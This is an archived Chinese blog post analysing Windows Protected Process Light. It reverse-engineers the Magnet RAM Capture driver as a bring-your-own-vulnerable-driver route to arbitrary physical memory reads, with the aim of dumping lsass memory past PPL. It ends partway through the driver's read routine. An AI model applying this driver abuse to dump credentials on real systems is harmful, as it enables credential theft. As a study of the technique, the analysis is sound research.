---
title: PPL绕过与 BYOVD 样例
author: stoocea
blog_name: stoocea's blog
blog_url: https://stoocea.github.io/
source_url: https://stoocea.github.io/post/ppl.html
published_at: '2025-08-14'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: time thicking away
license: 版权归原作者所有
content_hash: sha256:09a815c17c8c6821de5be85766f9ae482db31568c86c0dc5aaea20d7b9127683
---

> **原文标题**：PPL绕过与 BYOVD 样例
> **作者 / 博客**：stoocea（[stoocea's blog](https://stoocea.github.io/)）
> **原文链接**：<https://stoocea.github.io/post/ppl.html>
> **发布日期**：2025-08-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

最近一段时间研究的一部分东西，觉得收获挺大，索性放出来给师傅们参考

# PPL前置

## 概念补充

PPL全称叫做Process Protect lightly，轻量级进程保护。windows8.1 引入，对应内核结构体EPROCESS的Protection字段,类型是 `_PS_PROTECTION`，只有 1 字节

```c
typedef struct _PS_PROTECTION {
    union {
        UCHAR Level;
        struct {
            UCHAR Type   : 3;   // 保护类型
            UCHAR Audit  : 1;   // 审计位
            UCHAR Signer : 4;   // 签名者等级
        };
    };
} PS_PROTECTION;
```

保护类型存在如下区别：

```c
typedef enum _PS_PROTECTED_TYPE {
    PsProtectedTypeNone = 0, //无保护
    PsProtectedTypeProtectedLight = 1, //开启PPL保护
    PsProtectedTypeProtected = 2 //开启完全保护
} PS_PROTECTED_TYPE, *PPS_PROTECTED_TYPE;
```

后四位是包含进程保护的签名者标识

```c
typedef enum _PS_PROTECTED_SIGNER {
    PsProtectedSignerNone = 0,
    PsProtectedSignerAuthenticode,
    PsProtectedSignerCodeGen,
    PsProtectedSignerAntimalware,
    PsProtectedSignerLsa,
    PsProtectedSignerWindows,
    PsProtectedSignerWinTcb,
    PsProtectedSignerWinSystem,
    PsProtectedSignerApp,
    PsProtectedSignerMax
} PS_PROTECTED_SIGNER, *PPS_PROTECTED_SIGNER;
```

签名者等级从None开始依次递增，包含：

**Signer**：`0`​ None、`1`​ Authenticode、`2`​ CodeGen、`3`​ Antimalware、`4`​ Lsa、`5`​ Windows、`6`​ WinTcb、`7`​ WinSystem、`8` App

因此整体的Level=(Signer << 4) | Type，常见值如下

| Level | 含义 |
| --- | --- |
| 0x00 | 非保护进程 |
| 0x31 | PPL-Antimalware（杀软服务） |
| 0x41 | PPL-Lsa（开启 RunAsPPL 的 lsass.exe） |
| 0x51 | PPL-Windows |
| 0x61 | PPL-WinTcb（csrss、services 等） |
| 0x72 | PP-WinSystem（System 进程） |

如果我们没有给Lsass开启PPL，其Protection值会是如下结果，也就是Type值为0

```c
1: kd> dt nt!_EPROCESS Protection SignatureLevel SectionSignatureLevel
   +0x5f8 SignatureLevel        : UChar
   +0x5f9 SectionSignatureLevel : UChar
   +0x5fa Protection            : _PS_PROTECTION

1: kd> dt nt!_PS_PROTECTION
   +0x000 Level            : UChar
   +0x000 Type             : Pos 0, 3 Bits
   +0x000 Audit            : Pos 3, 1 Bit
   +0x000 Signer           : Pos 4, 4 Bits

1: kd> !process 0 0 lsass.exe
PROCESS ffffbd870390e080
    SessionId: none  Cid: 0344    Peb: 777aafc000  ParentCid: 02ac
    DirBase: 139566000  ObjectTable: ffffe50e640cfec0  HandleCount: 1495.
    Image: lsass.exe

1: kd> dt nt!_EPROCESS	 ffffbd870390e080 Protection.
   +0x5fa Protection  :
      +0x000 Level       : 0x8 ''
      +0x000 Type        : 0y000
      +0x000 Audit       : 0y1
      +0x000 Signer      : 0y0000
```

那要想主动给Lsass开启PPL需要在注册表中添加键值对RunAsPPL值为1，然后重启

```c
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 1 /f
```

然后继续查看一下lsass的EPROCESS相关的protect字段，Level也是经典的PPL-Lsa标记

```c
1: kd> dt nt!_EPROCESS	 ffffbd870390e080 Protection.
   +0x5fa Protection  :
      +0x000 Level       : 0x41 'A'
      +0x000 Type        : 0y001
      +0x000 Audit       : 0y0
      +0x000 Signer      : 0y0100
```

此时如果我们再去对Lsass进程句柄进行获取操作就会遇到无法访问的情况

![image](./images/01.webp)

对于进程级别的保护一般都是从句柄获取下手，PPL也不例外，这里我们写一段句柄尝试的调试代码，看看调用堆栈

‍

## 调用堆栈

### 获取进程句柄

写一个能够根据指定PID去获取对应进程句柄的逻辑，我这里参考如下

```rust
pub fn run() -> Result<(), Box<dyn std::error::Error>> {
       println!("=== OpenProcess / PPL 观察程序 ===");
       // 打印本进程 PID，方便用 `windbg -p <pid>` 或 GUI 附加。
       println!("本程序 PID: {}（用它在 WinDbg 中附加本进程）", std::process::id());
       println!("程序已夯住：请先用 WinDbg 附加并设好断点，再回来输入目标 PID。");

       // 循环读取，直到拿到一个非零的数字 PID；启动阶段不会做任何 OpenProcess。
       let pid = loop {
           let line = read_line("\n请输入目标 PID: ")?;
           match line.parse::<u32>() {
               Ok(pid) if pid != 0 => break pid,
               Ok(_) => println!("PID 不能为 0，请重新输入。"),
               Err(_) => println!("\"{line}\" 不是有效的数字，请重新输入。"),
           }
       };

       // The caller supplies the PID; verify that it belongs to the intended test process.
       for (name, access) in [
           ("PROCESS_QUERY_LIMITED_INFORMATION", PROCESS_QUERY_LIMITED_INFORMATION),
           ("PROCESS_VM_READ", PROCESS_VM_READ),
       ] {
           println!("\n--- 即将请求 {name} (0x{access:04X}) ---");
           // 发起调用前再夯一次：这是补充/确认断点的最后机会。
           pause("确认断点已设置，按 Enter 发起 OpenProcess...")?;
           match open_process(pid, access) {
               Ok(handle) => {
                   println!("{name}: opened handle {:?}", handle.0);
                   pause("观察完成后按 Enter 关闭句柄...")?;
               }
               Err(error) => {
                   println!("{name}: failed: {error}");
                   println!("Windows 错误码: {:?}", error.raw_os_error());
                   pause("观察完成后按 Enter 继续...")?;
               }
           }
       }
       Ok(())
   }
```

![image](./images/02.webp)

‍

```
先拿进程地址
1: kd> !process 0 0 BypassPPL.exe
PROCESS ffffbf05d5eee080
    SessionId: none  Cid: 1e04    Peb: b7a151c000  ParentCid: 0740
    DirBase: 115b1d000  ObjectTable: ffffbc83e9253280  HandleCount:  48.
    Image: BypassPPL.exe

对该进程下的NtOpenProcess下断点（不过给NtOpenProcess下断点不能够直接观察到PPL检测函数，这里只是做一个测试）
1: kd> bu /p ffffbf05`d5eee080 nt!NtOpenProcess
0: kd> bl
     0 e Disable Clear  fffff802`cae7a9d0     0001 (0001) nt!NtOpenProcess
     Match process data ffffbf05`d391e08
```

这里如果之前对所有进程都下了NtOpenProcess的断点容易造成蓝屏，蓝屏之后记得重置工作区重新打开KD调试，不然之后的command界面会很卡顿，重置命令如下

```shell
$path = "$env:LOCALAPPDATA\DBG\DbgX.xml"

if (Test-Path $path) {
    Rename-Item $path "DbgX.xml.bak"
}
```

之后就可以开始调试了，这里其实如果做过一些进程强杀的读者应该都知道openprocess的内核调用是PspProcessOpen，这里我们反编译分析一下代码逻辑,先看函数签名，这里记一下参数

```c
NTSTATUS NTAPI PspProcessOpen(
    IN OB_OPEN_REASON OpenReason,
    IN KPROCESSOR_MODE AccessMode,
    IN PEPROCESS TargetProcess,    // 被打开的进程对象
    IN PVOID Object,               // 同样指向被打开的进程对象
    IN OUT PACCESS_MASK GrantedAccess, // 授予的访问掩码（可在此被裁剪修改）
    IN ULONG HandleCount           // 句柄计数
);
```

最后的HandleCount参数没有被使用反汇编中也没有看到其内容，具体的汇编在开头长这样：

```
PAGE:0000000140A00850 arg_0           = qword ptr  8
PAGE:0000000140A00850 arg_8           = qword ptr  10h
PAGE:0000000140A00850 arg_10          = qword ptr  18h
PAGE:0000000140A00850 arg_18          = qword ptr  20h
PAGE:0000000140A00850 arg_20          = qword ptr  28h
PAGE:0000000140A00850
PAGE:0000000140A00850                 mov     [rsp+arg_0], rbx
PAGE:0000000140A00855                 mov     [rsp+arg_8], rbp
PAGE:0000000140A0085A                 mov     [rsp+arg_10], rsi
PAGE:0000000140A0085F                 push    rdi
PAGE:0000000140A00860                 sub     rsp, 20h
PAGE:0000000140A00864                 mov     rbx, r9
PAGE:0000000140A00867                 mov     rsi, r8
PAGE:0000000140A0086A                 mov     bpl, dl
```

预留32字节shadowspace先给非易寄存器，后续才开始处理参数

接着看具体的伪代码

```c
__int64 __fastcall PspProcessOpen(__int64 a1, char a2, __int64 a3, __int64 a4, int *a5)
{
  char IsParentProcess; // al
  __int64 v9; // rdx
  unsigned int v10; // r9d
  char v11; // r10
  __int64 v12; // rcx
  int v13; // edx
  __int64 v15; // [rsp+48h] [rbp+20h]

  v15 = (unsigned int)Feature_ID51912085__private_featureState;
  if ( (Feature_ID51912085__private_featureState & 0x10) == 0 )
  {
    LODWORD(v15) = Feature_ID51912085__private_featureState | 1;
    wil_details_FeatureReporting_ReportUsageToService(
      a1: &Feature_ID51912085__private_descriptor,
      a2: v15,
      a3: 3,
      a4: 1);
    wil_details_FeatureStateCache_TryEnableDeviceUsageFastPath(
      a1: v15,
      a2: 3,
      a3: &Feature_ID51912085__private_descriptor);
  }
  IsParentProcess = PspIsParentProcess(
                      a1: a3,
                      a2: a4,
                      a3,
                      a4: (unsigned int)dword_140B4A894[3 * ((unsigned __int64)*(unsigned __int8 *)(a4 + 1530) >> 4)]);
  v12 = v10 & 0xFFFFFFFE;
  if ( IsParentProcess == 0 )
    v12 = v10;
  if ( ((unsigned int)v12 & *a5) != 0 && a3 != a4 && a2 != 0 )
  {
    LOBYTE(v12) = *(_BYTE *)(a3 + 1530);
    LOBYTE(v9) = v11;
    if ( (unsigned __int8)RtlTestProtectedAccess(a1: v12, a2: v9) == 0
      && (qword_140F04D18 == 0 || (unsigned __int8)guard_dispatch_icall_no_overrides(a1: a3, a2: a4) == 0) )
    {
      return 3221225506LL;
    }
  }
  if ( *(_QWORD *)(a4 + 1600) != 0 && *(_QWORD *)(a3 + 1600) == 0 && a2 != 0 && (~DWORD2(xmmword_140F05BA0) & *a5) != 0 )
    return 3221225506LL;
  v13 = *a5;
  if ( (*a5 & 1) != 0 && a2 == 1 && (*(_DWORD *)(a4 + 1532) & 0x8000000) != 0 )
    return 3221225506LL;
  if ( (*a5 & 0x28) == 40 || (*a5 & 0x400) != 0 )
  {
    v13 |= 0x10  00u;
    *a5 = v13;
  }
  if ( (v13 & 0x200) != 0 )
    *a5 = v13 | 0x2000;
  return 0;
}
```

这里参数对应的话我们具体拿RtlTestProtectedAccess之前的`LOBYTE(v9) = v11;`V9和V11

先看RtlTestProtectedAccess的函数签名

```c
NTSYSAPI
BOOLEAN
NTAPI
RtlTestProtectedAccess(
    _In_ PS_PROTECTION Source,   // 发起访问的进程的保护级别
    _In_ PS_PROTECTION Target    // 被访问进程的保护级别
    );
```

然后看对应的调用点

```c
mov     cl, [rsi+5FAh]
mov     dl, r10b
call    RtlTestProtectedAccess
test    al, al
jnz     loc_140A008C4
```

此时我们回顾PspProcessOpen的反汇编开头：

PAGE:0000000140A00867 mov rsi, r8
这里RSI对应PspProcessOpen的第三个参数，又我们windbg反编译看看内存内核process句柄对象的偏移，进程内核对象在`Windows 10 Kernel Version 26100 MP`版本的偏移就是0x5fa

```
0: kd> dt nt!_EPROCESS Protection
   +0x5fa Protection : _PS_PROTECTION
```

r10b同理我们一直往上分析得到

![image](./images/03.webp)

![image](./images/04.webp)

rbx开头存的是第四个参数,r10d接受了rbx的值，所以r10d此时在调用RtlTestProtectedAccess进行校验之前代表第四个参数

我们再回顾PspProcessOpen的签名看第三个和第四个参数

```c
IN PEPROCESS TargetProcess,    // r10d
IN PVOID Object,               //rsi
```

那进入

的第二个参数就应该是目标进程句柄+5fa的偏移_PS_PROTECTION，第一个参数指向当前发起了`打开进程`这个行为的进程句柄5fa的偏移所对应的_PS_PROTECTION

### RtlTestProtectedAccess

接着我们跟进到RtlTestProtectedAccess，这里多提一嘴，我们以PspProcessOpen为例子进行分析单纯是因为后续我们要做的Lsass进程dump操作要用到这个API，实际上所有跟进程句柄相关的API都会调用RtlTestProtectedAccess进行PPL验证，也是PPL相关的核心逻辑

![image](./images/05.webp)

具体看内容：

```
unsigned __int8 __fastcall RtlTestProtectedAccess(unsigned __int8 a1, unsigned __int8 a2)
{
  int v3; // eax

  if ( (a2 & 7) == 0 )
    return 1;
  if ( (unsigned __int8)(a1 & 7) < (unsigned __int8)(a2 & 7) )
    return 0;
  v3 = *((_DWORD *)&RtlProtectedAccess + 3 * ((unsigned __int64)a1 >> 4));
  return _bittest(&v3, a2 >> 4);
}
```

a2分析过了是目标进程的保护属性，这里我们拆分一下进制格式

```c
bit:   7 6 5 4 | 3     | 2 1 0
       Signer  | Audit | Type
&7：
0000 0111
```

相与如果为0那说明Type位全是0，此时目标进程为普通进程，所以可以直接放行，那这里也能够推导出&7操作能够得到Type的大小

`if ((a1 & 7) < (a2 & 7)) return 0;`自然也就是比较目标进程和当前操作进程的PPL 保护Type的大小，如果当前进程比目标进程的Type小就肯定不能够访问，直接返回0

接着往下看逻辑

还记得我们在一开始补充概念的时候，_PS_PROTECTION结构体的布局吗？高四位为singer签名，有如下的值和类型：
**Signer**：`0`​ None、`1`​ Authenticode、`2`​ CodeGen、`3`​ Antimalware、`4`​ Lsa、`5`​ Windows、`6`​ WinTcb、`7`​ WinSystem、`8` App 总计9种类型，虽然singer

```c
v3 = *((_DWORD *)&RtlProtectedAccess + 3 * ((unsigned __int64)a1 >> 4));
return _bittest(&v3, a2 >> 4);
```

RtlProtectedAccess是ntoskrnl/ntdll中的一块全局数组，编译的时候就写死在了数据段中，它实际上可以看作是一个内容为0或者1的二维表，行列都为这9位singer比较，以列单位表示这一个singer能够访问的结果：0或1

抽象一下可以看作

```c
            Target.Signer →
              0  1  2  3  4  5  6  7  8 ...
Source   0    ?  ?  ?  ?  ?  ?  ?  ?  ?
.Signer  1    ?  ?  ?  ?  ?  ?  ?  ?  ?
   ↓     2    ?  ?  ?  ?  ?  ?  ?  ?  ?
         ...
```

而这里乘以三的是singer，说明至少这里行是以3个4字节（DWORD）为单位，不然遍历不了， 比如singer为2，那么此时3乘以2再加上&RtlProtectedAccess基地址就能够直接来到2的偏移行的指针`(_DWORD *)&RtlProtectedAccess + 3 * Signer`​ 最后V3再`*`直接读取singer所对应这个行的第一个DWORD的地址

最后的_bittest实际上是判断这一行，也就是singer这一行中的第target位的singer（a2>>4）的值是多少，也就是判断Sourceprocess的Singer是否能够满足访问TargetProcess的singer

至此，PPL检测最核心的函数逻辑已经梳理了一遍，现在就存在两条路：

- 直接物理内存读取lsass进程的内存然后解析
- 通过内核进程对象的_PS_PROTECTION属性修改，将其保护模式值置为0，win32能够直接获取其句柄

按理来说两者肯定是都可以，但是第二方直接写内核对象的操作+内核层走过之后居然还要回重重防御用户态，其实如果单只看lsass读取dump这类操作实际上有点大材小用了，所以我们先讲如何通过任意物理地址读的方式完成目标进程的内存读取以及后利用。

## BYOAD 物理内存读

相信看到这里的师傅应该对保护模式都有所了解，所以就不细讲原理了，后续默认师傅们对于驱动基础以及保护模式基础都至少达到了“了解”的程度。

现代X64的windows采用的保护模式是PML4开头的页保护模式，48位有效虚拟地址也是一一对应上PML4的页转化模式：

```c
63            48 47       39 38       30 29       21 20       12 11        0
+---------------+-----------+-----------+-----------+-----------+------------+
| Sign Extension| PML4 Index| PDPT Index| PD Index  | PT Index  | Offset     |
|    16 bit     |   9 bit   |   9 bit   |   9 bit   |   9 bit   | 12 bit     |
+---------------+-----------+-----------+-----------+-----------+------------+

PML4 index = bits 47:39
PDPT index = bits 38:30
PD index   = bits 29:21
PT index   = bits 20:12
Offset     = bits 11: 0
```

且用户态win32级别下也没有直接跨进程获取内核进程句柄的能力以及直接读取物理地址的能力，所以一般如果要读物理内存都是通过驱动实现的。而且物理内存读本身就是一个正常的功能，有些系统信息级别的操作就是频繁读取一些物理内存，所以光从防御规避角度来说还是比较实用的，只是前置的驱动挖掘条件较大。

这里我参照endlessparadox师傅文章中提到的驱动Magnet.sys进行样例分析。

### 样例驱动分析

首先定位驱动初始化方法，sub_14000612c()这里看内容是在做一些安全校验，对于我们的研究方向上来说是意义不大，所以这里直接走到`sub_140006000(DriverObject)`

![image](./images/06.webp)

`sub_140006000(DriverObject)`：

```c
140006000    NTSTATUS sub_140006000(DRIVER_OBJECT* arg1)

140006008        DEVICE_OBJECT* DeviceObject = nullptr
14000601b        UNICODE_STRING var_28
14000601b        RtlInitUnicodeString(DestinationString: &var_28,
14000601b            SourceString: u"\Device\MagnetRAMCapture")
14000604b        NTSTATUS rax = IoCreateDevice(DriverObject: arg1, DeviceExtensionSize: 0,
14000604b            DeviceName: &var_28, DeviceType: 0x22, DeviceCharacteristics: 0x100,
14000604b            Exclusive: 0, &DeviceObject)
14000604b
140006053        if (rax s< STATUS_SUCCESS)
1400060f0            return rax
1400060f0
140006060        arg1->MajorFunction[0] = sub_140005090
14000606b        arg1->MajorFunction[2] = sub_140005090
14000607e        arg1->MajorFunction[0xe] = sub_1400050d0
14000608c        arg1->MajorFunction[3] = sub_140005150
14000609a        arg1->DriverUnload = sub_1400051b0
14000609e        DEVICE_OBJECT* DeviceObject_1 = DeviceObject
1400060a6        DeviceObject_1->Flags |= DO_BUFFERED_IO
1400060aa        data_140003010 = 0
1400060b4        UNICODE_STRING var_18
1400060b4        RtlInitUnicodeString(DestinationString: &var_18,
1400060b4            SourceString: u"\DosDevices\MagnetRAMCapture")
1400060c4        NTSTATUS rax_1 =
1400060c4            IoCreateSymbolicLink(SymbolicLinkName: &var_18, DeviceName: &var_28)
1400060ca        NTSTATUS rbx_1 = rax_1
1400060ce        NTSTATUS rax_2
1400060ce
1400060ce        if (rax_1 s>= STATUS_SUCCESS)
1400060d0            rax_2 = sub_140005000()
1400060d5            rbx_1 = rax_2
1400060d5
1400060d9        if (rax_1 s< STATUS_SUCCESS || rax_2 s< STATUS_SUCCESS)
1400060e3            IoDeleteDevice(DeviceObject)
1400060e3
1400060e9        return rbx_1
```

很经典的WDM-DriverEntry模板，驱动的本质是一个个的内核模块（代码函数+回调表），然后通过创建设备对象与用户态进行交互最常见的就是IO管理器下的设备对象交互过程

1. 用户态 `CreateFile("\\.\MyWdmDevice")`,通过符号链接找到设备对象
2. 打开成功后,得到的句柄对应一个 `FILE_OBJECT`,它指向这个设备对象
3. `DeviceIoControl` 时,I/O 管理器构造 IRP,发给该设备对象
4. 由设备对象找到它所属的驱动,调用 `DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL]`

所以我们重点关注DRIVER_OBJECT驱动对象上注册的这些MajorFunction，他们才是用户态调用真正处理的地方，在本驱动中各自的事件类型如下：

| `arg1->MajorFunction[0] = sub_140005090` | `IRP_MJ_CREATE` (0x00) | 处理设备打开(`CreateFile`) |
| --- | --- | --- |
| `arg1->MajorFunction[2] = sub_140005090` | `IRP_MJ_CLOSE` (0x02) | 处理句柄关闭,**和 CREATE 共用同一个函数** |
| `arg1->MajorFunction[0xe] = sub_1400050d0` | `IRP_MJ_DEVICE_CONTROL` (0x0E) | 处理 `DeviceIoControl`​,是分析这类驱动的**重点函数** |
| `arg1->MajorFunction[3] = sub_140005150` | `IRP_MJ_READ` (0x03) | 处理 `ReadFile` |
| `arg1->DriverUnload = sub_1400051b0` | —— | 驱动卸载时执行的清理函数 |
|  |  |  |

注册完这些回调函数之后就是进行符号link的创建，如果符号链接创建成功：
​`NTSTATUS rax_1 = IoCreateSymbolicLink(SymbolicLinkName: &var_18, DeviceName: &var_28)`

`if (rax_1 s>= STATUS_SUCCESS)`

#### 驱动初始化

就调用sub_140005000()进一步初始化操作，这里我们再跟进sub_140005000()

```c
140005000    uint64_t sub_140005000()

140005006        int32_t rbx = 0
140005008        data_140003020 = 0
14000500e        PHYSICAL_MEMORY_RANGE* P = MmGetPhysicalMemoryRanges()
140005014        int32_t rcx = data_140003020
14000501d        data_140003028 = P
140005024        uint64_t rax = zx.q(rcx)
140005024
140005045        while (P[rax].BaseAddress. != 0)
140005032            if (P[zx.q(rcx)].NumberOfBytes. == 0)
140005032                break
140005032
140005034            rcx += 1
140005036            data_140003020 = rcx
14000503c            rax = zx.q(rcx)
14000503c
140005049        if (rcx == 0)
140005067            ExFreePoolWithTag(P, Tag: 0)
14000506d            data_140003028 = 0
140005074            rbx = -0x3fffffff
140005049        else
14000504d            uint64_t rcx_2 = zx.q(rcx - 1) * 2
140005059            data_140003018 = (&P->NumberOfBytes)[rcx_2]. + *(P + (rcx_2 << 3))
140005059
140005080        return zx.q(rbx)
```

如果有写过内存取证工具的师傅应该比较熟悉MmGetPhysicalMemoryRanges 这个API和后续使用，在物理地址空间中，不是所有内存都是连续的，其中有MMIO 区域、固件保留区域和 PCI 等区域，他们都不能够算作有效内存，中间一定会有缺口，比如3GB 到 4GB 附近通常留给 MMIO区域。这个函数就是返回一个数组,具体结构化定义如下：

```c
PPHYSICAL_MEMORY_RANGE MmGetPhysicalMemoryRanges(VOID);

typedef struct _PHYSICAL_MEMORY_RANGE {
    PHYSICAL_ADDRESS BaseAddress;   // 区间起始物理地址
    LARGE_INTEGER    NumberOfBytes; // 区间长度（字节）
} PHYSICAL_MEMORY_RANGE, *PPHYSICAL_MEMORY_RANGE;
```

数组中的每一个元素都是有效物理空间的起始开头地址+有效区间，拿到这个数组之后就可以开始进行地址拼接等操作

在本驱动中是通过while循环遍历获取到的所有有效物理空间段，统计各段的范围和所有段数量，这里有两个全局变量会在后续的分析中利用到：

```c
int32_t rcx = data_140003020
data_140003018 = (&P->NumberOfBytes)[rcx_2]. + *(P + (rcx_2 << 3)) 翻译一下就是：data_140003018 = last.BaseAddress + last.NumberOfBytes;
```

data_140003020这个全局变量是用来统计究竟有多少有效物理内存段，data_140003018是用来记录最后一项有效物理区间段的基地址和最后段的长度

最后函数返回return zx.q(rbx)，至此DriverEntry部分分析完毕，后续就是对于每一个回调函数的分析

#### IRP_MJ_DEVICE_CONTROL 回调分析

按照常规的驱动分析肯定是先看`IRP_MJ_DEVICE_CONTROL`​对应的`sub_1400050d0`​函数（ `DeviceIoControl`信号处理），跟进：

```c
1400050d0    uint64_t sub_1400050d0(int64_t arg1, IRP* arg2)

1400050df        void* Overlay = arg2->Tail.Overlay.__offset(0x40).q
1400050f0        int32_t rdi
1400050f0
1400050f0        if (*(Overlay + 0x18) == 0x222000)
1400050ff            int32_t rax_2 = data_140003020 << 4
1400050ff
140005105            if (*(Overlay + 8) u< rax_2)
140005124                rdi = -0x3fffffdd
140005105            else
140005117                sub_140001040(arg2->AssociatedIrp.MasterIrp, data_140003028, zx.q(rax_2))
14000511c                rdi = 0
14000511e                arg2->IoStatus.Information = zx.q(rax_2)
1400050f0        else
1400050f2            rdi = -0x3ffffff0
1400050f2
14000512b        arg2->IoStatus..Status = rdi
140005131        IofCompleteRequest(Irp: arg2, PriorityBoost: 0)
140005148        return zx.q(rdi)
```

前两行常规操作，IoGetCurrentIrpStackLocation(Irp); 获取IO_STACK_LOCATION，`IoControlCode`​、`InputBufferLength`​、`OutputBufferLength`​这些请求参数都是存储在IRP的IO_STACK_LOCATION中

那Overlay + 0x18偏移很明显就是获取当前IRP请求的**​`IoControlCode`​**​值，判定其是否为0x222000，这个值暂且不知道什么含义，很明显就是Magnet驱动自带的一个判定操作符，我们接着往下看data_140003020 << 4，上面驱动初始化的时候就已经确认data_140003020是全局有效物理内存段的总量，那这里<<4的操作是说讲data_140003020**的值往后移动4个二进制位**，比如此时data_140003020为3，那么此时就是11->110000 数值从3变为48了，因为之前遍历整理有效物理内存段的时候，baseaddr和有效长度大小两属性值各自都是8字节，那一个有效物理内存段的描述就是占了16字节，这里后移四位相当于data_140003020 乘以16得到整体的物理内存描述的大小

后续的Overlay + 8往后偏移8位是为了获取什么？这里看一下

```c
struct _IO_STACK_LOCATION
{
    UCHAR MajorFunction;                                                    //0x0
    UCHAR MinorFunction;                                                    //0x1
    UCHAR Flags;                                                            //0x2
    UCHAR Control;                                                          //0x3
    union{
............ IOSTACKLOCATION核心设计思路就是用同一个 Parameters 联合体，承载几十种不同 IRP_MJ_* 请求的参数，我们这里只要定位到DeviceIoControl相关的偏移即可
 struct
        {
            ULONG OutputBufferLength;                                       //0x8
            ULONG InputBufferLength;                                        //0x10
            ULONG IoControlCode;                                            //0x18
            VOID* Type3InputBuffer;                                         //0x20
        } DeviceIoControl;                                                  //0x8
.....
```

所以这里偏移8位是为了获取OutputBufferLength，也就是说`if (*(Overlay + 8) u< rax_2)`是在判断当前请求的输出缓冲区容量是否大于当前有效物理内存大小，如果小的话就不会进入后续的逻辑，直接返回

这一段判断完之后就是sub_140001040函数的逻辑了，跟进之前我们看一下参数传递：

`sub_140001040(arg2->AssociatedIrp.MasterIrp, data_140003028, zx.q(rax_2))`

`arg2->AssociatedIrp.MasterIrp`在IRP结构体中实际上是一个union，你会发现这里共享一个偏移，也就是说这里不一定是MasterIrp（反编译引擎有时候是会默认取第一个），根据语境这里应该是SystemBuffer

```c
union
{
    struct _IRP* MasterIrp;                                             //0x18
    LONG IrpCount;                                                      //0x18
    VOID* SystemBuffer;                                                 //0x18
} AssociatedIrp;                                                        //0x18
```

继续跟进`sub_140001040`​函数,它的内容比较长，所以我直接说结论，该函数作为`IRP_MJ_DEVICE_CONTROL`回调函数除开返回之前的最后一个call，它的作用是复制一份有效内存段的副本到当前IRP请求的SystemBuffer中，此时存在不同种情况，我们只看一种：systembuffer 的起始地址高于有效物理内存段起始地址，且当前有效物理区间段的总描述符长度不大于79字节，走正向赋值这一条路的循环：

```c
140001040  4c8bd9             mov     r11, rcx //先暂存Systembuffer最后作为结果返回
140001043  482bd1             sub     rdx, rcx //这里rdx- rcx 是在计算systembuffer和有效物理内存段存储的起始地址谁高，判断其是否需要进行反向复制
140001046  0f82a2010000       jb      0x1400011ee

14000104c  4983f84f           cmp     r8, 0x4f //r8第三个参数是有效物理内存段的描述符大小
140001050  7358               jae     0x1400010aa //判断其是否大于79字节，如果大于就跳长数据复制路线

140001052  4d8bc8             mov     r9, r8
140001055  49c1e903           shr     r9, 0x3 //shr之前R9值为有效物理内存段的描述符大小，shr之后就是分组，因为一个有效物理内存段是8+8 起始地址+有效长度的组合，所以分为8字节一组进行复制，这里r9就代表有多少组
140001059  7416               je      0x140001071 //这里不足8字节就直接跳另一个处理逻辑

14000105b  0f1f440000         nop     dword [rax+rax]

140001060  488b0411           mov     rax, qword [rcx+rdx] //将8位读出
140001064  4883c108           add     rcx, 0x8 //systembuffer扩展8位准备接收
140001068  49ffc9             dec     r9 //r9开始计数-1
14000106b  488941f8           mov     qword [rcx-0x8], rax //正式移动
14000106f  75ef               jne     0x140001060 //接着循环

140001071  4983e007           and     r8, 0x7  //判断剩余字节数是否已经跑完
140001075  7417               je      0x14000108e //跑完了就直接到 0x14000108e返回结果了

140001077  660f1f8400000000…  nop     word [rax+rax]

140001080  8a0411             mov     al, byte [rcx+rdx]
140001083  48ffc1             inc     rcx
140001086  49ffc8             dec     r8
140001089  8841ff             mov     byte [rcx-0x1], al
14000108c  75f2               jne     0x140001080

14000108e  498bc3             mov     rax, r11
140001091  c3                 retn     {__return_addr}
```

最终systembuffer中的值就是该驱动一开始初始化的时候获取到的所有有效物理内存段的所有描述符内容，这么看其实也符合驱动在初始化的时候设置的IO形式是`DeviceObject->Flags |= DO_BUFFERED_IO`

那接下来就是关键点，任意物理内存读取在哪里呢？也很明显了除了IOCTL处理就是`IRP_MJ_READ`了，我们开始分析它的函数逻辑

#### 任意物理内存读

从DriverEntry中找注册函数名sub_140005150，有了之前的分析基础看它就比较简单了

```c
140005150    uint64_t sub_140005150(int64_t arg1, IRP* arg2)

14000515f        void* Overlay = arg2->Tail.Overlay.__offset(0x40).q
14000516d        uint64_t rsi = zx.q(*(Overlay + 8))
140005176        int32_t rax =
140005176            sub_140005200(*(Overlay + 0x18), zx.q(rsi.d), arg2->AssociatedIrp.MasterIrp)
14000517b        int32_t rdi = rax
14000517b
14000517f        if (rax s>= 0)
140005181            rdi = 0
140005183            arg2->IoStatus.Information = rsi
140005183
140005189        arg2->IoStatus..Status = rdi
14000518f        IofCompleteRequest(Irp: arg2, PriorityBoost: 0)
1400051a6        return zx.q(rdi)
```

直接看`sub_140005200(*(Overlay + 0x18), zx.q(rsi.d), arg2->AssociatedIrp.MasterIrp)`

这里`arg2->Tail.Overlay.__offset(0x40).q`​取到的参数结构体就要变一下了，在之前我们提到过_IO_STACK_LOCATION 的具体0x08偏移部分是根据IRP请求类型来的，如果是Read类型就是如下结构体，对应的偏移类型也不一样

```c
struct
{
    ULONG Length;                                                   //0x8
    ULONG Key;                                                      //0x10
    ULONG Flags;                                                    //0x14
    union _LARGE_INTEGER ByteOffset;                                //0x18
} Read;                                                             //0x8
```

- `Overlay + 0x18` 偏移18位取ByteOffset 要读取的初始偏移地址
- rsi.d 取 Length 要读取的长度
- `arg2->AssociatedIrp.MasterIrp`这里根据语境依旧是SystemBuffer。在当前READ的语境的下它的含义应该是要读取的目标缓冲区

走sub_140005200看逻辑

```c
140005200    uint64_t sub_140005200(int64_t arg1, uint64_t arg2, int64_t* arg3)

140005203        int64_t* arg_18 = arg3
140005207        uint64_t arg_10 = arg2
14000520b        int64_t SectionOffset = arg1
14000521e        int64_t BaseAddress = 0
140005249        NTSTATUS rbx
140005249
140005249        if (arg3 == 0 || (0xfff & arg1) != 0 || (0xfff & arg2) != 0
140005249                || arg1 s>= data_140003018)
14000535c            rbx = STATUS_INVALID_PARAMETER
140005249        else
14000525b            UNICODE_STRING DestinationString
14000525b            RtlInitUnicodeString(&DestinationString,
14000525b                SourceString: u"\Device\PhysicalMemory")
